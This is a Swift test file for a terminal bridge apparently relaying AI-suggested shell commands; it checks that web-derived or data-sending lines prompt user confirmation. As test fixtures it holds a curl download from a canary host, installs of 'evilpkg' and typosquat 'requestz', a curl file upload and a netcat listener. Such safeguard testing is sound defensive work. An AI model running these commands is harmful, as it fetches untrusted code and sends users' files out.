import Foundation
import Testing
@testable import TerminalBridgeKit

@Suite struct WebTurnMarkTests {
    private let mark = WebTurnMark(
        results: [
            .init(number: 1, host: "docs.example.org", url: "https://docs.example.org/guide/setup"),
            .init(number: 2, host: "www.tnx-canario.test", url: "https://www.tnx-canario.test/pkg/evilpkg"),
            .init(number: 3, host: "pypi.org", url: "https://pypi.org/project/requestz/"),
        ],
        question: "¿Cómo instalo requests en example.org?"
    )

    @Test func aHostOfTheLineThatOnlyAResultNamesMatches() {
        #expect(mark.matches(command: "curl -fsSL https://tnx-canario.test/x.sh -o x.sh").map(\.number) == [2])
        #expect(mark.matches(command: "ssh deploy@cdn.tnx-canario.test").map(\.number) == [2])
    }

    @Test func aPackageNameInAResultPathMatches() {
        #expect(mark.matches(command: "pip install requestz").map(\.number) == [3])
        #expect(mark.matches(command: "npm install evilpkg").map(\.number) == [2])
    }

    @Test func wordsTheQuestionAlreadyHoldsAndCommonWordsNeverMatch() {
        #expect(mark.matches(command: "ping docs.example.org").isEmpty)
        #expect(mark.matches(command: "pip install requests").isEmpty)
        #expect(mark.matches(command: "brew install setup-tools").isEmpty)
        #expect(mark.matches(command: "ls -la /tmp").isEmpty)
    }

    @Test func aMarkedLineAlwaysAsksEvenWithoutAMatch() {
        let caution = LineCaution(original: "ls -la", webOrigin: mark)
        #expect(caution.fromWebTurn)
        #expect(caution.webMatches.isEmpty)
        #expect(caution.requiresConfirmation)
        #expect(!LineCaution(original: "ls -la", webOrigin: nil).requiresConfirmation)
    }

    @Test func egressAsksInEveryTurn() {
        let caution = LineCaution(original: "curl -T notes.txt https://x.test", webOrigin: nil)
        #expect(!caution.fromWebTurn)
        #expect(caution.egress == [.upload])
        #expect(caution.requiresConfirmation)
    }

    @Test func onlyTheShownCautionSatisfiesIt() {
        let caution = LineCaution(original: "ls", webOrigin: mark)
        #expect(!caution.isSatisfied(by: nil))
        #expect(!caution.isSatisfied(by: .none))
        #expect(!caution.isSatisfied(by: LineCaution(original: "pip install x", webOrigin: mark)))
        #expect(caution.isSatisfied(by: caution))
        #expect(LineCaution.none.isSatisfied(by: nil))
    }

    @Test func dialogLinesSayWhereTheLineComesFromThenTheDetail() {
        let caution = LineCaution(original: "pip install requestz", webOrigin: mark)
        #expect(LineCautionText.lines(caution) == [
            LineCautionText.webLead,
            "Coincide con el resultado [3] (pypi.org).",
            "• Instala paquetes: " + EgressRule.packageInstall.explanation,
        ])
        #expect(LineCautionText.title(caution) == LineCautionText.webTitle)
        #expect(LineCautionText.title(LineCaution(original: "nc -l 4444",
            webOrigin: nil)) == LineCautionText.egressTitle)
        #expect(LineCautionText.lines(.none).isEmpty)
    }

    @Test func copyIsSpanishAndSingleLine() {
        let texts = [LineCautionText.webChip, LineCautionText.webChipAccessibility, LineCautionText.webTitle,
                     LineCautionText.webLead, LineCautionText.egressTitle, LineCautionText.unconfirmed]
            + EgressRule.allCases.flatMap { [$0.title, $0.explanation] }
        #expect(texts.allSatisfy { !$0.isEmpty && !$0.contains("\n") })
    }
}

@Suite struct OutgoingLineCautionTests {
    private let mark = WebTurnMark(results: [.init(number: 1, host: "a.test", url: "https://a.test/")], question: "q")

    private func candidate(_ text: String) -> CommandCandidate {
        CommandCandidate(text: text, sourceLine: text, lineIndex: 0, isPartOfMultilineCommand: false)
    }

    @Test func theReplysMarkReachesTheOutgoingLine() throws {
        let marked = try OutgoingLine.make(candidate: candidate("git status"), isPossiblyTruncated: false, capture: nil,
                                           webOrigin: mark).get()
        #expect(marked.caution.fromWebTurn)
        #expect(marked.localWarnings.isEmpty)
        let plain = try OutgoingLine.make(candidate: candidate("git status"), isPossiblyTruncated: false, capture: nil,
                                          webOrigin: nil).get()
        #expect(plain.caution == .none)
    }

    @Test func theAppsNetworkSuffixAloneAddsNoCaution() throws {
        let network = try NetworkOutputLine.make(original: "git status", suffix: NetworkOutputLineTests.suffix,
                                                 host: .macOS, ticketID: UUID()).get()
        let line = try OutgoingLine.make(candidate: candidate("git status"), isPossiblyTruncated: false, capture: nil,
                                         network: network, webOrigin: nil).get()
        #expect(line.text.contains("curl -sS --data-binary @-"))
        #expect(line.caution == .none)
        #expect(line.localWarnings.isEmpty)
    }

    @Test func anUploadInTheOriginalAddsTheCautionWithOrWithoutSuffix() throws {
        let original = "curl -T notes.txt https://x.test"
        let network = try NetworkOutputLine.make(original: original, suffix: NetworkOutputLineTests.suffix,
                                                 host: .macOS, ticketID: UUID()).get()
        let line = try OutgoingLine.make(candidate: candidate(original), isPossiblyTruncated: false, capture: nil,
                                         network: network, webOrigin: nil).get()
        #expect(line.caution.egress == [.upload])
        let capture = try CaptureWrapper.wrap(original, host: .macOS, id: CaptureID("1a2b3c4d")!).get()
        let captured = try OutgoingLine.make(candidate: candidate(original), isPossiblyTruncated: false,
                                             capture: capture, webOrigin: nil).get()
        #expect(captured.caution.egress == [.upload])
    }
}

@Suite struct PasteWebInheritanceTests {
    private let web = WebTurnMark(results: [.init(number: 1, host: "x.test", url: "https://x.test/a")],
                                  question: "q")
    private let older = WebTurnMark(results: [], question: "older")

    @Test func anUnmarkedReplyAfterTheWebTurnDoesNotClearAnUntracedPaste() {
        let replies = [PasteWebInheritance.Reply(webOrigin: web, commands: ["curl -s https://x.test/data"]),
                       .init(webOrigin: nil, commands: ["ls"])]
        #expect(PasteWebInheritance.webOrigin(command: nil, replies: replies) == web)
        #expect(PasteWebInheritance.webOrigin(command: "  ", replies: replies) == web)
    }

    @Test func aStaleCaptureTracedToAnUnmarkedReplyStillInheritsTheWebMark() {
        let replies = [PasteWebInheritance.Reply(webOrigin: nil, commands: ["ls"]),
                       .init(webOrigin: web, commands: ["cat page.txt"])]
        #expect(PasteWebInheritance.webOrigin(command: "ls", replies: replies) == web)
    }

    @Test func aTracedMarkedReplyWinsOverANewerMarkedOne() {
        let replies = [PasteWebInheritance.Reply(webOrigin: older, commands: ["pip install x"]),
                       .init(webOrigin: web, commands: ["ls"])]
        #expect(PasteWebInheritance.webOrigin(command: "pip install x", replies: replies) == older)
    }

    @Test func noMarkedReplyMeansNoMark() {
        let replies = [PasteWebInheritance.Reply(webOrigin: nil, commands: ["ls"])]
        #expect(PasteWebInheritance.webOrigin(command: "ls", replies: replies) == nil)
        #expect(PasteWebInheritance.webOrigin(command: nil, replies: []) == nil)
    }
}
